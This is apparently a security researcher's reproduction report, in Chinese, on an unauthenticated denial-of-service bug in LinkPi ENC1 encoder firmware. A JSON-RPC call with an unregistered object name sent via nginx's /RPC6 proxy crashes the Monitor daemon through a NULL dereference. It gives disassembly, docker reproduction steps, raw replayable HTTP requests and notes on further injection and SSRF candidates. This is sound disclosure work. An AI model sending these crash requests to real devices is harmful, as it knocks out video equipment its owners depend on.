# VULN-jsonrpc-null-deref-dos —— LinkPi ENC1 20260930 nginx `/RPC*` 反代未认证空指针解引用（libLinkBase `JsonRPCServer::call` 未知对象名 → SIGSEGV，vendor RPC daemon 崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1（HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`）
- 发现来源：本轮自审（vendor 公共库 `libLinkBase.so.1.0.0` 的 `JsonRPCServer::call`
  + nginx `web.conf` 的 `/RPC*` 反代规则）
- 漏洞组件：`/usr/lib/libLinkBase.so.1.0.0` 的 `JsonRPCServer::call(QString, QList<QVariant>)`
  （0x3078c）。该库被全部 8 个 vendor RPC daemon 依赖（`objdump -p` 的 `NEEDED libLinkBase.so.1`：
  `Monitor`、`NetManager`、`PortCtrl`、`Encoder`、`mqtt`、`PTZ`、`OLED`、`Logger`；
  每个二进制的反汇编都引用 `JsonRPCServer` 构造/方法，本轮以 `/link/bin/Monitor` 实测）。
- 暴露面：nginx `web.conf` 把 `/RPC*` 无条件反代到各 daemon（无认证、无 header 校验）：
  `/RPC`→6001 Encoder、`/RPC2`→6002 NetManager、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、
  `/RPC5`→7010 PTZ、`/RPC6`→7020 Monitor、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger。
  本轮 PoC 走 `/RPC6` → `127.0.0.1:7020` → `/link/bin/Monitor`（Qt JSON-RPC daemon，
  注册 object `remote` 与 `gpio`）。
- 根因（反汇编，`libLinkBase.so.1.0.0`）：
  1. `JsonRPCServer::call` 把 method 拆成 `object.function` 两段；
  2. 0x30998 用 `QMapData<QString,QObject*>::findNode` 在 `this+0x10` 的 object map
     里查 object 名，0x3099c `cmp r0,#0`，0x309a8 `beq 0x3112c`（找不到 object）；
  3. 找不到时走了「插入默认值」分支：0x311c8 `createNode` 插入该未知 object 名的新节点，
     其 value 是 **NULL QObject\***：0x31214 `movne r3,#0`、0x31218 `strne r3,[r5,#0x10]`、
     0x3121c `strne r3,[sp,#0x94]`，然后 0x31228 `b 0x309ac`；
  4. 0x309ac `ldr r0,[sp,#0x94]`（= NULL）→ 0x309b0 `ldr r3,[r0]` → **空指针解引用
     → SIGSEGV**（随后 0x309b4/0x309b8 的 `ldr r3,[r3]` / `blx r3` 都走不到）。
  正常路径在 object 找到时把 `[r0,#0x10]`（QObject*）放进 `[sp,#0x94]`（0x309a0/0x309a4），
  所以只有「object 名未知」才会走到 NULL。function 名未知（object 已知）不会崩：
  只记录 `call func "..." failed` 并返回 `{"result": null}`（对照见 §6）。
- 触发（经 nginx 80 端口、未认证）：
  1. `POST /RPC6` JSON-RPC `{"id":1,"jsonrpc":"2.0","method":"rpcz_<hex>.no_such_method","params":[]}`
  - 任一未登记的 object 前缀（本轮实测 `rpcz_e20f27d8.no_such_method`；另实测无 `.` 的
    `{"method":"zzz"}` 同样触发崩溃）都会使 `/link/bin/Monitor` 进程立即
    `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` 退出。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`（Web UI 有 `session.php` 会话门）
  - 对照 2：`POST /RPC6` `gpio.getState` → 200 `{"id":1,"jsonrpc":"2.0","result":null}`
    （已知 object、未知 function：daemon 存活）
  - 触发：`POST /RPC6` `rpcz_e20f27d8.no_such_method` → HTTP **502 Bad Gateway**
  - 复查：再次 `POST /RPC6` `gpio.getState` → 仍 502（daemon 已死，不自动恢复）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302 `/login.php`（nginx/php-fpm 不受影响）
  - 容器日志 `/tmp/monitor.log` 尾部：`qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
- 证据：`evidence/VULN-jsonrpc-null-deref-dos.pcap`（见 §5）、
  `poc/VULN-jsonrpc-null-deref-dos.py`、本报告
- 估计严重度：CWE-476（NULL Pointer Dereference）→ 未认证远端 daemon 崩溃（DoS），
  CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**（见 §2 关于重启逻辑的边界说明）

## 2. 前置条件与边界

- 前置条件：
  - **目标 daemon 必须处于运行状态**。真实固件启动链无条件拉起各 daemon：
    `/link/shell/init.sh` 第 14 行 `/link/bin/Logger &`、第 16 行 `/link/bin/NetManager &`，
    第 20 行 `/link/shell/app.sh start &`；`app.sh` 的 `default_programs` 包含
    php/nginx/NetManager/Encoder/Monitor/OLED/PTZ/PortCtrl/mqtt 等，`start_monitor()`
    每 `sleep 3` 检查一次并把缺失的程序重新拉起（`mk_mon_monitor()` 对并非
    HI3521DV100/3531DV100/3531DV200/3516CV610 的芯片返回 `sleep 3 && /link/bin/Monitor`）。
    即出厂设备默认运行这些 daemon。
  - 本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx，见 `REPORT-CVE-2026-155911.md` §3）
    没有自动拉起任何 daemon，因此**在实验容器内按固件启动方式手工启动它**（不改镜像、不加
    特权、不发布新端口）：
    ```bash
    docker exec -d linkpi_enc1_20260930 sh -c \
      'QT_QPA_PLATFORM=offscreen QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms \
       LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/Monitor > /tmp/monitor.log 2>&1'
    ```
    之后 nginx 的 `/RPC6`（80 端口）即把请求反代到 `127.0.0.1:7020`。
- 不需要的条件：无需会话、无需 Digest、无需任何 header/凭据；不需要设备重启。
- 边界（如实记录，影响定级）：
  - **真实设备上 `app.sh` 的 `start_monitor` 循环每 3 秒会拉起被杀掉的 daemon**
    （`/tmp/app.monitor.list` 含 Monitor 的 `sleep 3 && /link/bin/Monitor`）。
    所以单次请求造成的是「加入队尾的一次进程崩溃 + 约 3 秒以上的 RPC 不可用窗口」
    （期间所有在飞的 RPC/录像控制调用失败），持续 DoS 需要攻击者反复发请求
    （每 ≤3 秒一次即可维持，无需额外权限/状态，符合 CVSS AC:L 的
    「sustained while the attacker continues to deliver the attack」）。
    实验容器 `entry.sh` 未运行 `app.sh`，所以本次实测中 Monitor 保持死亡（502 持续）。
  - 每个 daemon 都链接同一个 `libLinkBase` 并注册 `JsonRPCServer`（`objdump` 复核，见 §1），
    但本轮**只实测了 Monitor（/RPC6）**；其余 7 个 daemon（Encoder 容器内起不来，
    NetManager/Logger/mqtt/PTZ/OLED 等本轮测试中不稳定或未逐个做崩溃实测）未逐个形成
    PASS 证据，仅从公共库层面记录为同一根因的受影响面。
  - 该 NULL 解引用是进程级崩溃；不会造成持久化破坏（map 里的 NULL 节点随进程死亡消失），
    也不是 RCE（未发现配合的利用路径）。
  - 未测：真实设备（非容器）上 `start_monitor` 重启窗口的实际可观测性。

## 3. 复现环境

- 固件/镜像同 `REPORT-CVE-2026-155911.md` §3：
  - 固件 zip sha256 `49da4ff840d53b0d387c6ef12e64fa16cca16b1b307d5b282749b4fe90cb0e90`；
    `rootfs.img` sha256 `b04bb2e636de9803542e8154d771b975e0bb29cf4d176fe4e6a5329519b48920`
  - 镜像 `linkpi-enc1:20260930`，digest
    `sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57059）；
    nginx/1.22.1、PHP/8.0.28
- 本轮改动：**仅实验容器内**启动 vendor `/link/bin/Monitor`（见 §2），镜像未改；
  容器内除 `/tmp/monitor.log` 外无其它落盘改动。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1_20260930 linkpi-enc1:20260930
PORT=$(docker port linkpi_enc1_20260930 80/tcp | sed 's/.*://')
# 按固件 init.sh/app.sh 的方式启动 vendor Monitor（镜像 entry.sh 不启动它）
docker exec -d linkpi_enc1_20260930 sh -c \
  'QT_QPA_PLATFORM=offscreen QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms \
   LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/Monitor > /tmp/monitor.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<unknown object>` 名；5 个请求全部带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `POST /RPC6` `gpio.getState`（有界重试至 daemon 就绪） | 200 `{"id":1,"jsonrpc":"2.0","result":null}` |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `POST /RPC6` `rpcz_<8hex>.no_such_method` | 502 Bad Gateway（daemon SIGSEGV） |
| 4 | `POST /RPC6` `gpio.getState` | 502（仍死，不自动恢复） |
| 5 | `GET /dashboard.php` | 302 `/login.php`（web 层不受影响） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：`POST /RPC6` 已注册对象 + 未知函数 → HTTP 200 `{"result": null}`（daemon 存活，分发正常）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 68
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3a6ea2d56aca8be127c4efed
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "gpio.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 2 步：对照：`GET /dashboard.php` → 302（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3a6ea2d56aca8be127c4efed
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=34e5584d69c08114a6e4b38fa3ba81b7; path=/
Location: /login.php
```

### 第 3 步：触发：`POST /RPC6` 方法名的对象前缀是未注册对象 → `{<random>.no_such_method}` → 502（`/link/bin/Monitor` 段错误崩溃）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3a6ea2d56aca8be127c4efed
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_e20f27d8.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 4 步：验证：再发基线的已知方法 → 仍 502（daemon 没有自行恢复）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 68
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3a6ea2d56aca8be127c4efed
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "gpio.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3a6ea2d56aca8be127c4efed
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=fc7c133c64f22abeeeb415eb513aaed5; path=/
Location: /login.php
```

## 5. 判定依据（证据）

### 5.1 PCAP

- `evidence/VULN-jsonrpc-null-deref-dos.pcap`：**66 帧**；
  sha256 `bc75e7c142a390f67a0a682f1f120c60087bcd425cd7037ee33e9af182bdf014`
- nonce：`RV-3a6ea2d56aca8be127c4efed`（MANIFEST 同名；PCAP 原始字节含该
  `X-Repro-Nonce` 头，共 5 处）
- 抓包：iface `lo0`，filter `tcp port 57059`
- 帧序列（tshark 复核）：
  - 请求 6 `POST /RPC6`（`gpio.getState`）→ 响应 9（200）
  - 请求 19 `GET /dashboard.php` → 响应 21（302）
  - 请求 32 `POST /RPC6`（`rpcz_e20f27d8.no_such_method`）→ 响应 35（502）
  - 请求 46 `POST /RPC6`（`gpio.getState`）→ 响应 49（502）
  - 请求 59 `GET /dashboard.php` → 响应 61（302）
  - 共 66 帧、5 条 HTTP 会话（5 个请求均带 X-Repro-Nonce）

### 5.2 关键响应 / 日志

- `gpio.getState` 响应体：`{"id": 1, "jsonrpc": "2.0", "result": null}`
- 触发请求响应：HTTP 502 `502 Bad Gateway`（nginx 无法连上已崩溃的 127.0.0.1:7020）
- 触发后复查：HTTP 502（持续）
- 容器内 `/tmp/monitor.log` 尾部：
  `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` / `Segmentation fault`
- 触发后容器内进程表无 `/link/bin/Monitor`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 触发前 `POST /RPC6 gpio.getState`（未认证） | 200，`result:null`（daemon 存活） | 200 |
| 对照 2 | 触发前 `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 触发 | `POST /RPC6` 未知 object 的 method | 502，daemon 崩溃 | 502；`signal 11` |
| 复查 | 再次 `POST /RPC6 gpio.getState` | 502（不自动恢复） | 502 |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他已测候选（未出条目，如实记录）

- **nginx 80 端口全部 RPC 反代映射**（`web.conf`）：`/RPC`→6001、`/RPC2`→6002、
  `/RPC3`→6003、`/RPC4`→6004、`/RPC5`→7010、`/RPC6`→7020、`/RPC7`→7030、
  `/RPC8`→7040、`/RPC9`→7050（`/RPC9` 无对应 vendor 二进制）；另 `/socket.io`→7857、
  `/logger.io`→7859、`/webrtc`→8081、`/config/`→`/link/config/` 等。
- **NetManager（6002，`/RPC2`）剩余方法**：全文件仅 0x18d1c / 0x18d48 两处 `system()`
  （`Worker::onNewEvent` 的 dhcpDone 分支，即已交付 `VULN-netmanager-rpc-cmd-injection`）；
  `newDevice` / `changeGW` / `delDevice` / `scanWifi` / `setSimpleWifi` / `getState`
  未发现第二处 exec 或任意文件写 → 与已交付条目同根因，不重复出条目。
- **PortCtrl（6003，`/RPC3`）**：`Worker::loadConfig` 仅 `system("iptables -F -t nat")`
  与 `sprintf("... --dport %d ... --to :%d", 端口 toInt())`（格式串固定、参数整数化），
  无字符串注入；容器内无 netfilter 时报错并段错误，未起。
- **Encoder（6001，`/RPC`）**：`Link::init`→`AntiCopy()`→`McuCheck::check()`（串口 MCU）
  失败 `qFatal("init error")`；绕过 board.json 与 Qt 平台插件后卡在 HiSilicon MPP
  （`open sys: No such file or directory`、`HI_MPI_SYS_Exit failed 0x2`）→ 硬件依赖，
  容器内起不来。其 `Config::loadConfig` 的 `system("cp ... ...bak")` 拼接与若干
  RPC 方法留作候选。
- **mqtt（6004，`/RPC4`）**：容器内 `LD_LIBRARY_PATH=/usr/qt/lib` 下能过库加载，
  监听后约 10ms 即 `SIGSEGV`（`si_addr=0x18`），无法稳定运行；方法面（strings 枚举）
  与 `/RPC4 mqtt.getMqttState` 单次可达（`{"connected": false}`），未能逐方法实测。
- **PTZ（7010，`/RPC5`）**：`onCheckOnvifDevice`/`onGetOnvifDevices`/`Streams` 走 gSOAP
  `onvif_detectDeviceByIpAddr`（wsdd Probe）对**调用方给的 IP**发 SOAP 请求 = SSRF 候选；
  无 `system()`/`/bin/sh` 引用；容器内 PTZ/OLED 在 init 后会自行 qemu 崩溃，未形成可
  稳定复现的 ≥7.0 影响证据（未实测外联）。
- **OLED（7030，`/RPC7`）**：meta 只暴露 `onWriteComFinish`/`onReceiveNotify`/`getOledType`
  三个方法，纯显示，无 exec/文件写。
- **Logger（7040，`/RPC8`）**：`VirtualTerminal::redirect` 需 `TIOCCONS`，容器内
  `ioctl TIOCCONS failed: Operation not permitted` 后 `exit 1`，起不来；RPC 方法
  `getLogs`/`clearLogs`/`onWriteComFinish`/`getConnectionCount` 为日志读取/清理。
- **Monitor（7020，`/RPC6`）其余方法**：`gpio.update(json)` 可写 `/link/config/button.json`
  （固定路径、schema 受控 → 只是配置写，未形成 ≥7.0）；`gpio.onGPIO` 的 click 分支会把
  button.json 里的 `click` 字符串当 JSON-RPC method 调用 `127.0.0.1:6001`
  （`JsonRPCClient::call`；6001 无监听时仅失败）；`RemoteStandard::direct` 的
  `system("fw_setenv led_enable ...")` 拼的是内部常量；`remote.onEvent` 等未发现攻击者可控
  字符串进 shell。
- **未启动服务**：`/socket.io`（7857，Monitor Remote）、`/logger.io`（7859，Logger）、
  `/webrtc`（8081）、rtmp 1935 / 8888 / 8801 / 8802 / 88 后端在容器内均无监听；
  `onvif`/`wsdd`、`tailscaled`、`frpc`、`rtty`、`Scriptor` 未起。
- **未实测候选（记录备查）**：`app.sh` 的 `mk_onvif_srvd()` 会把
  `net.getState` 返回的 `gw` 作为 `--ifs $eth` 未经引号拼进 `sh -c "$prog"`
  （`/link/shell/app.sh`）；攻击者可经 `/RPC2 net.update` 设置 `gw`。该路径需要
  `onvif_srvd` 未运行且 `app.sh start_monitor` 在跑（实验容器未跑 `app.sh`），
  本轮**未实测**，不作条目。

## 8. 参考

- 固件 `/usr/lib/libLinkBase.so.1.0.0`（`JsonRPCServer::call` 0x3078c、
  `QMapData<QString,QObject*>::findNode` 调用 0x30998、未命中分支 0x3112c–0x31228、
  NULL 解引用 0x309ac–0x309b8）；
  `/link/bin/Monitor`（`RPC::initRPC` 0x1ab98，addObject `remote` 0x1abf0、
  `gpio` 0x1ad90，listen 7020 0x1adbc）
- `/usr/nginx/conf/web.conf`（`location /RPC6 { proxy_pass http://127.0.0.1:7020/RPC; }`）
- `/link/shell/init.sh` 第 14/16/20 行；`/link/shell/app.sh` 的 `default_programs`、
  `start_monitor()`（236–275 行，`sleep 3` 重启循环）、`mk_mon_monitor()`（34–40 行）
- `REPORT-CVE-2026-155911.md`（镜像/固件环境）、
  `REPORT-VULN-netmanager-rpc-cmd-injection.md` §7（上轮把各 `/RPC*` 后端记为候选）
